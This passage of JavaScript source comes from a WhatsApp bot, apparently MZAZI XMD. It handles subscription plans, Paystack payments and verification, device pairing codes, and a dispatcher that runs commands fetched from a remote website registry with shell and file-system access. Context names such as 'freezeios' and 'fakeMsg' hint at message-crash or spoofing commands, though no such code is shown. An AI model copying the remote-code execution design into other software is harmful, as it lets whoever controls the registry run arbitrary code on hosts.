                        title: "🆓 FREE — 1 WhatsApp device",
                        description: `${prefix}pair 2547XXXXXXXX — start free, upgrade anytime`,
                      },
                    ],
                  },
                ],
              }),
            },
            {
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "📜 Menu",
                id: prefix + "menu",
              }),
            },
            {
              name: "cta_url",
              buttonParamsJson: JSON.stringify({
                display_text: "🌐 mzazi.shop",
                url: "https://mzazi.shop",
              }),
            },
          ],
        });
      } catch (e) {
        console.error("❌ PLANS MENU ERROR:", e?.message || e);
        // Fallback: plain text so the command still answers
        await mzazireply(
          whoLine +
          `💳 *MZAZI XMD PLANS*\n\n` +
          `🆓 FREE — 1 WhatsApp device\n` +
          `${planLines}\n\n` +
          `Pay from WhatsApp with:\n` +
          `• ${prefix}pay PLAN_5\n` +
          `• ${prefix}pay 10\n\n` +
          `After paying, use ${prefix}verify <reference>.`,
          { mentions }
        );
      }
    };

    // `.buy` (no plan arg) → MZAZI XMD main menu, as defined in the admin
    // registry (bot_commands.buy). Kept as a local function because `buy` is an
    // engine command — the bot must show this without a registry re-import.
    const sendWhatsappBuyMenu = async () => {
      try {

        // ── Menu banner + picture ──
        const bCustomPic = `./database/sessions/${botPhoneNum}/menu.jpg`;
        const bDefaultPic = "./media/menu.jpg";
        const bPicPath = fs.existsSync(bCustomPic) ? bCustomPic : bDefaultPic;

        // Banner art: a file if somebody has dropped one on the server, else the
        // bot's own profile photo — the same picture the reply card uses, so the
        // menu and the replies look like one product.
        let bImage = null;
        if (fs.existsSync(bPicPath)) {
          try { bImage = { buffer: fs.readFileSync(bPicPath) }; } catch {}
        }
        if (!bImage) {
          try {
            const dpUrl = await cardImageFor(mzazi, botPhoneNum);
            if (typeof fetch === "function" && /^https?:/i.test(dpUrl)) {
              const r = await fetch(dpUrl);
              if (r.ok) bImage = { buffer: Buffer.from(await r.arrayBuffer()) };
            }
          } catch {}
        }
        const bUpSec = Math.floor((Date.now() - startTime) / 1000);
        const bUpStr = Math.floor(bUpSec / 86400) + 'd ' + Math.floor((bUpSec % 86400) / 3600) + 'h ' + Math.floor((bUpSec % 3600) / 60) + 'm ' + (bUpSec % 60) + 's';
        const bNow = new Date();
        const bTimeStr = bNow.toLocaleTimeString('en-US', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: true });
        const bDateStr = bNow.toLocaleDateString('en-US', { weekday: 'long', year: 'numeric', month: 'long', day: 'numeric' });
        const bPushName = (m && m.pushName) || 'User';
        let bMode = '🌐 PUBLIC';
        try { const _s = loadJSON(settingsPath, { selfMode: false }); if (_s.selfMode) bMode = '🔒 SELF'; } catch (e) {}

        const bannerTxt = theme.restyle(
            "╔═════════════╗\n" +
            "║➥✦ " + fancyName(botName) + " ✦\n" +
            "╠═════════════╣\n" +
            "║➥┌──────────┐\n" +
            "║➥│ 👤 USER    : " + bPushName + "\n" +
            "║➥│ 📱 NUMBER  : " + botPhoneNum + "\n" +
            "║➥│ ⏱ UPTIME  : " + bUpStr + "\n" +
            "║➥│ 🕐 TIME    : " + bTimeStr + "\n" +
            "║➥│ 📅 DATE    : " + bDateStr + "\n" +
            "║➥│ 📌 VERSION : 3.2.1\n" +
            "║➥│ ⚙️ MODE    : " + bMode + "\n" +
            "║➥│ 🔱 PREFIX  : " + prefix + "\n" +
            "║➥│ OWNER     : MZAZI TECH\n" +
            "║➥└──────────┘\n" +
            "╚═════════════╝");

        await sendInteractiveMessage(mzazi, sender, {
            title: fancyName(botName),
            text: bannerTxt + '\n\n' + `👋 Welcome to ${theme.name}\n\nSelect a category from the menu below:`,
            footer: `⚡ Powered by ${fancyName(botName)}`,
            ...(bImage ? { image: bImage } : {}),
            interactiveButtons: [
                {
                    name: "single_select",
                    buttonParamsJson: JSON.stringify({
                        title: "📂 SELECT CATEGORY",
                        // ── This bot's own category set ──────────────────────
                        // Declared per bot in settings.js rather than hard-coded
                        // here, which is what lets MZAZI XMD list a structurally
                        // different menu instead of a recoloured copy of this one.
                        // Each row id is prefixed and must resolve to a real
                        // command in this bot's registry.
                        sections: (theme.categories || []).map((section) => ({
                            title: section.title,
                            rows: (section.rows || []).map((row) => ({
                                id: prefix + row.id,
                                title: row.title,
                                description: prefix + row.id + " — " + row.desc
                            }))
                        }))
                    })
                },
                {
                    name: "quick_reply",
                    buttonParamsJson: JSON.stringify({
                        display_text: "💳 XMD PLANS",
                        id: prefix + "plans"
                    })
                },
                {
                    name: "cta_url",
                    buttonParamsJson: JSON.stringify({
                        display_text: "🌐 mzazi.shop",
                        url: "https://mzazi.shop"
                    })
                }
            ]
        });

      } catch (e) {
        console.error("❌ MENU ERROR:", e);
        await mzazi.sendMessage(
            sender,
            {
                text: '❌ Menu error: ' + (e.message || e)
            },
            { quoted: m }
        );
      }
    };

    if (isPairingCommand) {
      // Pairing stays private-chat only, and it is now the ONLY thing that is:
      // the code it returns links a WhatsApp account to this bot, so publishing
      // it into a group would hand the linked-device step to whoever reads it.
      // Payment and panel commands are deliberately no longer gated (see below).
      if (isGroup) {
        await mzazireply("❌ Pairing is available in a private chat only.\n\nPayment commands (plans, pay, verify) work here in the group.");
        return;
      }

      const pairingArgs = whatsappCommand === "mzazibot" && ["pair", "connect"].includes(String(args[0] || "").toLowerCase())
        ? args.slice(1)
        : args;
      const requestedNumber = pairingArgs[0] || "";
      const accountId = resolveWhatsappAccountId(senderPureNumber, botPhoneNum);

      if (!accountId) {
        await mzazireply("❌ I could not identify your WhatsApp number. Please send this command from a normal private chat.");
        return;
      }

      if (!requestedNumber) {
        await mzazireply(
          `🔗 *WHATSAPP PAIRING*\n\n` +
          `Use:\n` +
          `• ${prefix}pair 2547XXXXXXXX\n` +
          `• ${prefix}connect 2547XXXXXXXX\n` +
          `• MZAZIBOT 2547XXXXXXXX\n\n` +
          `MZAZIBOT is the fixed command keyword. The displayed pairing code is generated securely by WhatsApp and changes for every request.`
        );
        return;
      }

      const validNumber = validatePhoneNumber(requestedNumber);
      if (!validNumber) {
        await mzazireply("❌ Invalid phone number. Use international format, for example: 254712345678.");
        return;
      }

      const currentSessions = loadJSON("./database/paired.json", []);
      if (currentSessions.some((session) => session.number === validNumber)) {
        await mzazireply("⚠️ This WhatsApp number is already paired. Use a different number or manage the existing session.");
        return;
      }

      try {
        const account = await getWhatsappSubscription(accountId);
        const globalSettings = loadJSON("./database/settings.json", {});
        if (globalSettings.premiumOnly && !isOwner && account.plan === "FREE") {
          await mzazireply(
            `❌ Pairing is currently premium-only.\n\nUse ${prefix}plans to choose a plan, then ${prefix}pay PLAN_5 to generate a Paystack payment link.`
          );
          return;
        }

        if (!isOwner && !(await canAddDevice(accountId))) {
          await mzazireply(
            `⚠️ *DEVICE LIMIT REACHED*\n\n` +
            `Plan: *${PLANS[account.plan]?.name || account.plan}*\n` +
            `Devices: *${account.deviceCount}/${account.maxDevices === 999 ? "Unlimited" : account.maxDevices}*\n\n` +
            `Use ${prefix}plans and ${prefix}pay PLAN_5 to upgrade.`
          );
          return;
        }

        await mzazireply("⏳ Generating a secure WhatsApp pairing code...");
        const code = await requestPairingCode(validNumber, accountId, { notifyTelegram: false, source: "whatsapp" });
        await syncSessionToDb(accountId, validNumber, "ACTIVE");

        await mzazireply(
          `✅ *PAIRING CODE READY*\n\n` +
          `📱 Number: *${validNumber}*\n` +
          `🔐 Code: *${code}*\n\n` +
          `On the phone you want to connect:\n` +
          `WhatsApp → Settings → Linked Devices → Link a Device → Link with phone number\n\n` +
          `⏳ The code expires shortly.`
        );
      } catch (error) {
        logger.error("WhatsApp pairing error:", error?.message || error);
        await mzazireply(`❌ Failed to generate the pairing code.\n\n${error?.message || "Please try again later."}`);
      }
      return;
    }

    // ── Plans and payment ────────────────────────────────────────────────────
    // Available in a group as well as in a DM. The account being paid for is
    // always the one whose WhatsApp number sent the command: in a group that is
    // the PARTICIPANT, and the reply names them so the rest of the group can see
    // whose link it is.
    const paymentCtx = isGroup
      ? { mentions: [msgSender] }
      : {};
    const paymentWho = isGroup ? `👤 @${senderNumber}\n\n` : "";

    if (isPlansCommand || (isPaymentCommand && !args[0])) {
      // `.buy` with no plan arg → the MZAZI XMD main menu (admin-defined).
      if (whatsappCommand === "buy") {
        await sendWhatsappBuyMenu();
        return;
      }
      await sendWhatsappPlans({ who: paymentWho, mentions: paymentCtx.mentions });
      return;
    }

    if (isPaymentCommand) {
      // The REAL phone number, not the raw jid digits: a Linked-ID chat addresses
      // the sender with an @lid whose digits are not a phone number, and keying a
      // payment to it created an account nobody could ever pay for.
      const accountId = resolveWhatsappAccountId(await senderPhoneNumber(), botPhoneNum);
      const planKey = planKeyFromInput(args[0]);
      if (!accountId) {
        await mzazireply(`${paymentWho}❌ I could not identify your WhatsApp account.`, paymentCtx);
        return;
      }
      if (!planKey || planKey === "FREE") {
        await mzazireply(`${paymentWho}❌ Choose a paid plan, for example: .pay PLAN_5, .pay 10, or .pay unlimited`, paymentCtx);
        return;
      }

      await mzazireply(`${paymentWho}⏳ Generating your secure Paystack payment link...`, paymentCtx);
      const result = await createWhatsappPayment(accountId, planKey);
      if (!result.success) {
        await mzazireply(`${paymentWho}❌ Could not create the payment link.\n\n${result.error || "Please try again later."}`, paymentCtx);
        return;
      }

      const plan = getPlanSummary(planKey);
      // Native interactive payment card: PAY NOW CTA button carries the
      // Paystack URL (no raw link in the text) + quick-reply Verify/Menu.
      // The Verify quick reply carries the reference, so the verification is
      // keyed to THIS payment rather than to whatever was typed last — and in a
      // group it still resolves for the member who tapped it, because the row is
      // indexed against the reference it was built with.
      try {
        await sendInteractiveMessage(mzazi, sender, {
          title: "💳 PAYMENT INITIATED",
          text:
            paymentWho +
            `📦 Plan: *${plan.name}*\n` +
            `💰 Amount: *KES ${plan.price}*\n` +
            `⏳ Validity: *${plan.days} days*\n` +
            `🔖 Reference: \`${result.reference}\`\n\n` +
            `👇 Tap *PAY NOW* to complete your payment, then tap *Verify Payment*.`,
          footer: `⚡ Powered by ${fancyName(botName)}`,
          interactiveButtons: [
            {
              name: "cta_url",
              buttonParamsJson: JSON.stringify({
                display_text: "🔗 PAY NOW",
                url: result.url,
              }),
            },
            {
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "✅ Verify Payment",
                id: `${prefix}verify ${result.reference}`,
              }),
            },
            {
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "📜 Menu",
                id: `${prefix}menu`,
              }),
            },
          ],
        });
      } catch (e) {
        console.error("❌ PAYMENT BUTTONS ERROR:", e?.message || e);
        // Fallback: plain text so the payment flow still works
        await mzazireply(
          `${paymentWho}💳 *PAYMENT INITIATED*\n\n` +
          `📦 Plan: *${plan.name}*\n` +
          `💰 Amount: *KES ${plan.price}*\n` +
          `⏳ Validity: *${plan.days} days*\n` +
          `🔖 Reference: \`${result.reference}\`\n\n` +
          `Pay here:\n${result.url}\n\n` +
          `After payment, send:\n${prefix}verify ${result.reference}`,
          paymentCtx
        );
      }
      return;
    }

    if (isVerifyCommand) {
      const reference = args.join(" ").trim();
      if (!reference) {
        await mzazireply(`${paymentWho}Usage: ${prefix}verify <payment-reference>`, paymentCtx);
        return;
      }

      await mzazireply(`${paymentWho}⏳ Verifying your Paystack payment...`, paymentCtx);
      // The participant's real number, so a group member's payment is verified
      // against their own account — and `verify` refuses a reference that belongs
      // to somebody else, which is what stops one member claiming another's.
      const accountId = resolveWhatsappAccountId(await senderPhoneNumber(), botPhoneNum);
      const result = await verifyWhatsappPayment(reference, accountId);
      if (!result.success) {
        await mzazireply(
          `${paymentWho}` + (result.alreadyProcessed
            ? "✅ This payment was already verified."
            : `❌ Payment verification failed.\n\n${result.error || "Please wait a moment and try again."}`),
          paymentCtx
        );
        return;
      }

      const plan = getPlanSummary(result.planKey);
      await mzazireply(
        paymentWho +
        `✅ *PAYMENT VERIFIED*\n\n` +
        `📦 Plan: *${plan?.name || result.planKey}*\n` +
        `📱 Devices: *${plan?.maxDevices === 999 ? "Unlimited" : plan?.maxDevices}*\n` +
        `⏳ Validity: *${plan?.days || 30} days*\n\n` +
        `You can now use ${prefix}pair 2547XXXXXXXX to connect a device.`,
        {
          ...paymentCtx,
          customButtons: [
            { id: `${prefix}pair`, text: "🔗 Pair Device" },
            { id: `${prefix}menu`, text: "📜 Menu" },
          ],
        }
      );
      return;
    }

    // ── WhatsApp PANEL reseller commands: .panel / .unlimited ────────────────
    // (Activation, size menu, automatic Pterodactyl provisioning — see lib/waPanel.js)
    {
      const panelHandled = await waPanel.handleCommand({
        mzazi,
        sender,
        isGroup,
        // Who the order belongs to. In a group `sender` is the group, so the
        // reseller is the participant; in a DM the two are the same jid.
        participant: msgSender,
        command,
        args,
        prefix,
        senderPhone: await senderPhoneNumber(),
      });
      if (panelHandled) return;
    }

    // ── Command dispatch ───────────────────────────────────────────────────────
    // All commands are imported from the website registry
    // (https://mzazi.shop/api/bot-command) and executed here.
    // Engine-only commands: .synccmd / .sync / .remote

    // Builds the execution context for imported commands — every module-scope
    // identifier the command bodies may reference, bound by name.
    const buildCommandContext = () => ({
      $: undefined,
      A: undefined,
      AI_APIS: undefined,
      ATTP: undefined,
      Above: undefined,
      Arial: undefined,
      Auto: undefined,
      Average: undefined,
      Be: undefined,
      Below: undefined,
      Bot: undefined,
      COLORS: undefined,
      COLS: undefined,
      Canvas: undefined,
      CanvasRenderingContext2D: undefined,
      Clean: undefined,
      Creating: undefined,
      D: undefined,
      DARE: undefined,
      DISABLED: undefined,
      Disabled: undefined,
      DisconnectReason: undefined,
      Dogs: undefined,
      Download: undefined,
      ENABLED: undefined,
      ERROR: undefined,
      Enabled: undefined,
      Failed: undefined,
      Free: undefined,
      Function: undefined,
      Genius: undefined,
      Group: undefined,
      Has: undefined,
      Invalid: undefined,
      JID: undefined,
      LocatonStc: undefined,
      LxP: undefined,
      MODE: undefined,
      Message: undefined,
      Mzazi: undefined,
      N: undefined,
      No: undefined,
      NodeCache: undefined,
      None: undefined,
      Not: undefined,
      OFF: undefined,
      ON: undefined,
      Owner: undefined,
      PUBLIC: undefined,
      PassThrough,
      Premium: undefined,
      Public: undefined,
      ROWS: undefined,
      SELF: undefined,
      Search: undefined,
      Self: undefined,
      TRUTH: undefined,
      Tech: undefined,
      TelegraPh: undefined,
      Typing: undefined,
      US: undefined,
      Unknown: undefined,
      UploadFileUgu: undefined,
      User: undefined,
      You: undefined,
      Z: undefined,
      Z0: undefined,
      _: undefined,
      __dirname,
      __filename,
      _adEnable: undefined,
      _dmFile: undefined,
      _dmSettings: undefined,
      _no: undefined,
      _ud: undefined,
      _uh: undefined,
      _um: undefined,
      _upSec: undefined,
      _us: undefined,
      a: undefined,
      active: undefined,
      actualUrl: undefined,
      addOwner,
      addWarn,
      address: undefined,
      admin: undefined,
      adminList: undefined,
      adminTag: undefined,
      adminTagTxt: undefined,
      all: undefined,
      allCommands: undefined,
      allGroups: undefined,
      allGroups2: undefined,
      allGrps: undefined,
      allGrps3: undefined,
      allMembers: undefined,
      amazing: undefined,
      amount: undefined,
      amps: undefined,
      angry: undefined,
      animated: undefined,
      ans: undefined,
      answer: undefined,
      answered: undefined,
      answers8: undefined,
      antibot: undefined,
      antidemote: undefined,
      antimentiongroup: undefined,
      antipromote: undefined,
      antitag: undefined,
      antitagadmin: undefined,
      antiviewonce: undefined,
      antonyms: undefined,
      api: undefined,
      apiUrl: undefined,
      apis: undefined,
      aquarius: undefined,
      are: undefined,
      area: undefined,
      args,
      aries: undefined,
      asciiArt: undefined,
      asciiResult: undefined,
      audio: undefined,
      audioCaption: undefined,
      audioRes: undefined,
      auth: undefined,
      author: undefined,
      auto: undefined,
      autoCommands2: undefined,
      available: undefined,
      average: undefined,
      avg: undefined,
      axios,
      b: undefined,
      bName: undefined,
      bTarget: undefined,
      backgroundArgb: undefined,
      baileys,
      bars: undefined,
      base64: undefined,
      be: undefined,
      before: undefined,
      bgHex: undefined,
      binResult: undefined,
      bio: undefined,
      black: undefined,
      blanks: undefined,
      blue: undefined,
      board: undefined,
      boardStr: undefined,
      body,
      bold: undefined,
      botChoice: undefined,
      botJid,
      botJids: undefined,
      botLid,
      botName,
      botNumber: undefined,
      botPhoneNum,
      botVersion: undefined,
      bottom: undefined,
      brandName: undefined,
      browser: undefined,
      btnBotName: undefined,
      btnPrefix: undefined,
      buf: undefined,
      buf2: undefined,
      buf3: undefined,
      buf5: undefined,
      bufBP: undefined,
      bufVV: undefined,
      buffer: undefined,
      bugType: undefined,
      buildMsgObj: undefined,
      bullets: undefined,
      businessMessageForwardInfo: undefined,
      businessOwnerJid: undefined,
      button: undefined,
      buttonId: undefined,
      buttonParamsJson: undefined,
      buttonText: undefined,
      buttons: undefined,
      byes: undefined,
      c: undefined,
      c1: undefined,
      c2: undefined,
      c4Id: undefined,
      cCount: undefined,
      calls: undefined,
      cancer: undefined,
      canvas: undefined,
      capricorn: undefined,
      caption: undefined,
      caption_: undefined,
      card: undefined,
      cards: undefined,
      careful: undefined,
      carouselCards: undefined,
      carouselMessage: undefined,
      caseData: undefined,
      caseMatches: undefined,
      cat: undefined,
      categories: undefined,
      center: undefined,
      cfg: undefined,
      cfg2: undefined,
      cfg3: undefined,
      cfg5: undefined,
      cfg5b: undefined,
      cfg6: undefined,
      cfg6b: undefined,
      cfg7: undefined,
      cfg8: undefined,
      cfg9: undefined,
      ch: undefined,
      chain: undefined,
      challenges: undefined,
      change: undefined,
      changeIcon: undefined,
      chars: undefined,
      chat: undefined,
      chatId: undefined,
      chatLabel: undefined,
      checkWin: undefined,
      choice: undefined,
      choices: undefined,
      chosen: undefined,
      chunk: undefined,
      chunkSize: undefined,
      chunks: undefined,
      clean: undefined,
      cleaned: undefined,
      cleanup: undefined,
      close: undefined,
      cmd: undefined,
      cmdTxt: undefined,
      cnData: undefined,
      cnRes: undefined,
      code: undefined,
      code2: undefined,
      coin: undefined,
      col: undefined,
      colNums: undefined,
      color: undefined,
      colorUrl: undefined,
      command,
      commonHeader: undefined,
      compliments: undefined,
      config,
      theme,
      confirm: undefined,
      conn: undefined,
      connection: undefined,
      contactExist: undefined,
      contacts: undefined,
      content: undefined,
      contentType: undefined,
      contextInfo: undefined,
      converted: undefined,
      cool: undefined,
      copiedText: undefined,
      copy_code: undefined,
      count: undefined,
      countStr: undefined,
      country: undefined,
      countryData: undefined,
      countryRes: undefined,
      cpuModel: undefined,
      createCanvas: undefined,
      createdAt: undefined,
      createdBy: undefined,
      cry: undefined,
      cryptoData: undefined,
      cryptoRes: undefined,
      ctx: undefined,
      ctxInfo: undefined,
      cur: undefined,
      cur2: undefined,
      cur3: undefined,
      currencies: undefined,
      currentDate: undefined,
      currentPlayer: undefined,
      currentSettings,
      currentStatus: undefined,
      customButtons: undefined,
      customMenuPic: undefined,
      customOwnerPic: undefined,
      cuteMessage: undefined,
      cyan: undefined,
      d: undefined,
      dareMessage: undefined,
      dares: undefined,
      data: undefined,
      date: undefined,
      dateStr: undefined,
      day: undefined,
      days: undefined,
      db,
      decoded: undefined,
      decoded2: undefined,
      defaultMenuPic: undefined,
      defaultOwnerPic: undefined,
      defaultSettings: undefined,
      degreesLatitude: undefined,
      degreesLongitude: undefined,
      delK: undefined,
      delKey: undefined,
      delOwner,
      desc: undefined,
      description: undefined,
      dfData: undefined,
      dfRes: undefined,
      dfRes2: undefined,
      dfText: undefined,
      dictData: undefined,
      dictRes: undefined,
      digit: undefined,
      directPath: undefined,
      disabled: undefined,
      disappearingMessagesInChat: undefined,
      display: undefined,
      displayList: undefined,
      displayName: undefined,
      displayText: undefined,
      display_text: undefined,
      dmSent: undefined,
      document: undefined,
      dosage: undefined,
      download: undefined,
      downloadCommands: undefined,
      downloadContentFromMessage: undefined,
      downloadErr: undefined,
      downloadMediaMessage,
      downloadUrl: undefined,
      download_url: undefined,
      drawBoard: undefined,
      dropPiece: undefined,
      dropped: undefined,
      duas: undefined,
      duration: undefined,
      durations: undefined,
      e: undefined,
      e2e8f0: undefined,
      edit: undefined,
      emoji: undefined,
      emoji1: undefined,
      emoji2: undefined,
      emojiMap2: undefined,
      emptyBoard: undefined,
      empty_moov: undefined,
      en: undefined,
      enable: undefined,
      enabled: undefined,
      encoded: undefined,
      endPing: undefined,
      endTime: undefined,
      entry: undefined,
      ephemeralMessage: undefined,
      err: undefined,
      error: undefined,
      escapeDrawtextText: undefined,
      eventMessage: undefined,
      exec,
      executorJid: undefined,
      executorNumber: undefined,
      exp: undefined,
      ext: undefined,
      extendedTextMessage: undefined,
      externalAdReply: undefined,
      extraGuestsAllowed: undefined,
      extract: undefined,
      extractedUrl: undefined,
      f: undefined,
      f1f5f9: undefined,
      faces: undefined,
      facts: undefined,
      failed: undefined,
      faithCommands: undefined,
      fakeKey: undefined,
      fakeMsg: undefined,
      fallback: undefined,
      fallbackAuto: undefined,
      fallbackData: undefined,
      fallbackErr: undefined,
      fallbackText: undefined,
      fallbackUrl: undefined,
      faststart: undefined,
      ffffff: undefined,
      ffmpeg,
      ffmpegCommand: undefined,
      fileEncSha256: undefined,
      fileLength: undefined,
      fileName: undefined,
      filePath: undefined,
      fileRes: undefined,
      fileSha256: undefined,
      fileSizeMB: undefined,
      filter: undefined,
      finalText: undefined,
      fire: undefined,
      flirts: undefined,
      floodReports: undefined,
      fm: undefined,
      fmId: undefined,
      fmt: undefined,
      font: undefined,
      fontPath: undefined,
      fontText2: undefined,
      fontType: undefined,
      fontWords: undefined,
      food: undefined,
      footer: undefined,
      forceError: undefined,
      format: undefined,
      formatBytes,
      fortunes: undefined,
      forward: undefined,
      forwardedNewsletterMessageInfo: undefined,
      forwardingScore: undefined,
      found: undefined,
      frag_keyframe: undefined,
      freeMem: undefined,
      freezeios: undefined,
      from: undefined,
      fromMe: undefined,
      fs,
      fullContent: undefined,
      fwdJid: undefined,
      fwdMsg: undefined,
      g: undefined,
      gText: undefined,
      game: undefined,
      gemini: undefined,
      genQuestion: undefined,
      generate: undefined,
      generateHighQualityLinkPreview: undefined,
      generateWAMessageContent: undefined,
      generateWAMessageFromContent,
      generateWaveform: undefined,
      genericName: undefined,
      getBotName,
      getChatbotStatus,
      getExt: undefined,
      getGroupSettings,
      getOwners,
      getQuotedMsg: undefined,
      getRes: undefined,
      getToggle,
      getWarns,
      gid: undefined,
      gifData: undefined,
      gifPlayback: undefined,
      gifRes: undefined,
      gm: undefined,
      gradient: undefined,
      gray: undefined,
      green: undefined,
      greetings: undefined,
      groupAdmins,
      groupArr: undefined,
      groupBanz: undefined,
      groupCommands: undefined,
      groupIds: undefined,
      groupIds2: undefined,
      groupMetadata: undefined,
      groupName: undefined,
      groupStatus: undefined,
      groupStatusMessageV2: undefined,
      groupUrl: undefined,
      groupWarns: undefined,
      groups: undefined,
      groups2: undefined,
      gs: undefined,
      gs8: undefined,
      guess: undefined,
      guessed: undefined,
      guessers: undefined,
      h: undefined,
      hadiths: undefined,
      hangStages: undefined,
      happy: undefined,
      hard: undefined,
      hasMedia: undefined,
      hasMediaAttachment: undefined,
      hasReminder: undefined,
      hash: undefined,
      headErr: undefined,
      headRes: undefined,
      header: undefined,
      headerGrad: undefined,
      headerType: undefined,
      headers: undefined,
      heapTotal: undefined,
      heapUsed: undefined,
      heart: undefined,
      height: undefined,
      hex: undefined,
      hexResult: undefined,
      hexToArgb: undefined,
      hiddenCount: undefined,
      hint: undefined,
      history: undefined,
      hmId: undefined,
      hmg: undefined,
      horoscopes: undefined,
      hour: undefined,
      hour12: undefined,
      hours: undefined,
      humidity: undefined,
      i: undefined,
      icon: undefined,
      icons: undefined,
      id: undefined,
      idx: undefined,
      image: undefined,
      imageBuffer: undefined,
      imageMessage: undefined,
      imageMsg: undefined,
      imageResponse: undefined,
      imageUrl: undefined,
      imgBuf: undefined,
      imgContent: undefined,
      imgErr: undefined,
      imgField: undefined,
      imgModeEmoji: undefined,
      imgPath: undefined,
      imgResponse: undefined,
      index: undefined,
      indications: undefined,
      indicator: undefined,
      info: undefined,
      info2: undefined,
      infoItems: undefined,
      infoLines: undefined,
      infoMessage: undefined,
      inner: undefined,
      innerMsg: undefined,
      innerType: undefined,
      input: undefined,
      insults2: undefined,
      interactiveButtons: undefined,
      interactiveMessage: undefined,
      interactiveMsg: undefined,
      ipData: undefined,
      ipData2: undefined,
      ipRes: undefined,
      ipRes2: undefined,
      isA: undefined,
      isAdmin,
      isAiSticker: undefined,
      isAnimated: undefined,
      isAvatar: undefined,
      isBotAdmin,
      isCanceled: undefined,
      isDraw: undefined,
      isForwarded: undefined,
      isFull: undefined,
      isGroup,
      isGroupOwner,
      isImage: undefined,
      isLottie: undefined,
      isOwner,
      isPaid,
      isPremium: undefined,
      isT: undefined,
      isTargetAdmin: undefined,
      isTargetOwner2: undefined,
      isTargetPaid: undefined,
      isVideo: undefined,
      item: undefined,
      itemWidth: undefined,
      iteration: undefined,
      j: undefined,
      jid: undefined,
      jidToNumber,
      jidUser: undefined,
      joinLink: undefined,
      jpegThumbnail: undefined,
      json: undefined,
      jsonStr: undefined,
      k: undefined,
      keepJids: undefined,
      keepSet: undefined,
      kenyaTime: undefined,
      key: undefined,
      kick: undefined,
      kicked: undefined,
      l: undefined,
      lData: undefined,
      lRes: undefined,
      label: undefined,
      labels: undefined,
      languages: undefined,
      lastDisconnect: undefined,
      lastLetter: undefined,
      lastPlayer: undefined,
      lastWord: undefined,
      lat2: undefined,
      latency: undefined,
      laugh: undefined,
      lavfi: undefined,
      left: undefined,
      len: undefined,
      length: undefined,
      leo: undefined,
      letter: undefined,
      level: undefined,
      libra: undefined,
      libx264: undefined,
      lifestyleCommands: undefined,
      limited: undefined,
      lines: undefined,
      link: undefined,
      ll: undefined,
      loadImage: undefined,
      loadJSON,
      local: undefined,
      location: undefined,
      locationMessage: undefined,
      logSystem,
      logger,
      lon2: undefined,
      long: undefined,
      love: undefined,
      lyricsOut: undefined,
      lyricsText: undefined,
      m,
      m2: undefined,
      makeWASocket: undefined,
      manufacturer: undefined,
      match: undefined,
      matches: undefined,
      mathResult: undefined,
      max: undefined,
      maxLen: undefined,
      maxRedirects: undefined,
      maxTries: undefined,
      maxVisible: undefined,
      maxWrong: undefined,
      meaning: undefined,
      meanings: undefined,
      media: undefined,
      mediaBuffer: undefined,
      mediaKey: undefined,
      mediaKeyTimestamp: undefined,
      mediaMsg5: undefined,
      mediaType: undefined,
      memberCount: undefined,
      memberList: undefined,
      members: undefined,
      memoryUsage: undefined,
      mentionMatch: undefined,
      mentioned: undefined,
      mentioned3: undefined,
      mentioned4: undefined,
      mentioned5: undefined,
      mentioned6: undefined,
      mentioned7: undefined,
      mentionedJid: undefined,
      mentions: undefined,
      menuCaption: undefined,
      menuImageBuffer: undefined,
      menuImagePath: undefined,
      menuPicPath: undefined,
      menuText: undefined,
      merchant_url: undefined,
      message,
      messageContextInfo: undefined,
      messageId: undefined,
      messageParamJson: undefined,
      messageSecret: undefined,
      metadata: undefined,
      midQualityFileSha256: undefined,
      middle: undefined,
      mimetype: undefined,
      min: undefined,
      minute: undefined,
      minutes: undefined,
      mocked: undefined,
      mode: undefined,
      mode2: undefined,
      modeEmoji: undefined,
      modeSet: undefined,
      modeSettings: undefined,
      modes: undefined,
      module,
      money: undefined,
      month: undefined,
      morseMap: undefined,
      morseToLetter: undefined,
      movflags: undefined,
      mp4: undefined,
      ms: undefined,
      msg: undefined,
      msgBP: undefined,
      msgObj: undefined,
      msgParts: undefined,
      msgRetryCounterCache: undefined,
      msgSender,
      music: undefined,
      myWarns: undefined,
      // Commands that answer through mzazireply are restyled there. The 21 that
      // call the socket directly — plus the relayMessage-based category menus —
      // would otherwise keep showing this bot's old name, so they get a socket
      // that restyles plain-text sends only. See theme.bindSocket.
      mzazi: theme.bindSocket(mzazi),
      // The unthemed socket, for the rare command whose text is the USER'S
      // words rather than the bot's own copy — `.hidetag` broadcasts an admin's
      // announcement, and the restyler maps plain ASCII onto italic letterforms
      // (and would mangle any URL in it into an unclickable string). Anything
      // cosmetic the theme adds is wrong for content the bot did not write.
      rawSocket: mzazi,
      mzazireply,
      n: undefined,
      name: undefined,
      nativeFlowInfo: undefined,
      nativeFlowMessage: undefined,
      newEmoji: undefined,
      newPrefix: undefined,
      newsletterJid: undefined,
      newsletterName: undefined,
      next: undefined,
      nextLetter: undefined,
      nextPlayer: undefined,
      nextSym: undefined,
      nfRes: undefined,
      nfText: undefined,
      ng: undefined,
      ngId: undefined,
      nglMsg: undefined,
      nhieStatements: undefined,
      nhies: undefined,
      no: undefined,
      noBlanks: undefined,
      none: undefined,
      normalizeJid,
      now: undefined,
      num: undefined,
      num2: undefined,
      num3: undefined,
      number: undefined,
      numeric: undefined,
      o: undefined,
      off: undefined,
      on: undefined,
      op: undefined,
      openfda: undefined,
      opp: undefined,
      opponent: undefined,
      ops: undefined,
      options: undefined,
      opts: undefined,
      orange: undefined,
      originalMessage: undefined,
      os,
      otherCmds: undefined,
      output: undefined,
      outputFile: undefined,
      overwriteNote: undefined,
      ownerCommands: undefined,
      ownerDM: undefined,
      ownerJid: undefined,
      ownerList2: undefined,
      ownerName: undefined,
      ownerNumber: undefined,
      ownerNumbers,
      ownerPicPath: undefined,
      ownerTxt: undefined,
      owners,
      ownersList,
      p: undefined,
      p1: undefined,
      p2: undefined,
      paidUsers,
      pairedMediaType: undefined,
      pairedUsers: undefined,
      pairingCodeGenerated: undefined,
      pairingSock: undefined,
      paper: undefined,
      paramsJson: undefined,
      participant: undefined,
      participants,
      parts: undefined,
      parts2: undefined,
      parts3: undefined,
      parts4: undefined,
      party: undefined,
      pass: undefined,
      path,
      payload: undefined,
      phonetic: undefined,
      photo: undefined,
      pick: undefined,
      pickedJid: undefined,
      pieceNum: undefined,
      pin: undefined,
      ping: undefined,
      pingColor: undefined,
      pingMs: undefined,
      pino,
      pipe: undefined,
